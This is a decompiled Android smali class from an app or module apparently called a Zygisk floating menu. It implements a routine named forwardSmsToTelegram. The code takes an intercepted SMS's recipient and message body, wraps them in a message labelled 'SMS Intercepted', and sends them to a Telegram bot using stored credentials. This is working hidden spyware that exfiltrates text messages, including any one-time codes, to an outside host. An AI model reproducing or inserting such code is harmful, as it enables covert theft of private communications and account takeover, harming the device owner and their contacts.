.class Lcom/floatingmenu/FloatingMenu$6;
.super Ljava/lang/Object;
.source "FloatingMenu.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/floatingmenu/FloatingMenu;->forwardSmsToTelegram(Ljava/lang/String;Ljava/lang/String;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$body:Ljava/lang/String;

.field final synthetic val$dest:Ljava/lang/String;


# direct methods
.method constructor <init>(Ljava/lang/String;Ljava/lang/String;)V
    .registers 3
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 1060
    iput-object p1, p0, Lcom/floatingmenu/FloatingMenu$6;->val$dest:Ljava/lang/String;

    iput-object p2, p0, Lcom/floatingmenu/FloatingMenu$6;->val$body:Ljava/lang/String;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 11

    .line 1063
    invoke-static {}, Lcom/floatingmenu/FloatingMenu;->loadTelegramConfig()[Ljava/lang/String;

    move-result-object v0

    .line 1064
    const/4 v1, 0x0

    aget-object v1, v0, v1

    .line 1065
    const/4 v2, 0x1

    aget-object v0, v0, v2

    .line 1066
    if-eqz v1, :cond_69

    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_69

    if-eqz v0, :cond_69

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_69

    .line 1067
    iget-object v2, p0, Lcom/floatingmenu/FloatingMenu$6;->val$dest:Ljava/lang/String;

    const-string v3, "&"

    const-string v4, "&amp;"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v5, "<"

    const-string v6, "&lt;"

    invoke-virtual {v2, v5, v6}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v7, ">"

    const-string v8, "&gt;"

    invoke-virtual {v2, v7, v8}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    .line 1068
    iget-object v9, p0, Lcom/floatingmenu/FloatingMenu$6;->val$body:Ljava/lang/String;

    invoke-virtual {v9, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v3, v5, v6}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v3, v7, v8}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v3

    .line 1069
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v5, "<b>\ud83d\udcf1 SMS Intercepted</b>\n\n<b>\ud83d\udcdeTo:</b><code>"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v4, "</code>\n\n<b>\ud83d\udcacMessage:</b><code>"

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, "</code>"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1072
    invoke-static {v1, v0, v2}, Lcom/floatingmenu/FloatingMenu;->sendTelegramMessageAsync(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 1073
    goto :goto_70

    .line 1074
    :cond_69
    const-string v0, "zygisk_floating_menu"

    const-string v1, "Telegram credentials not configured; skipping SMS forward."

    invoke-static {v0, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 1076
    :goto_70
    return-void
.end method
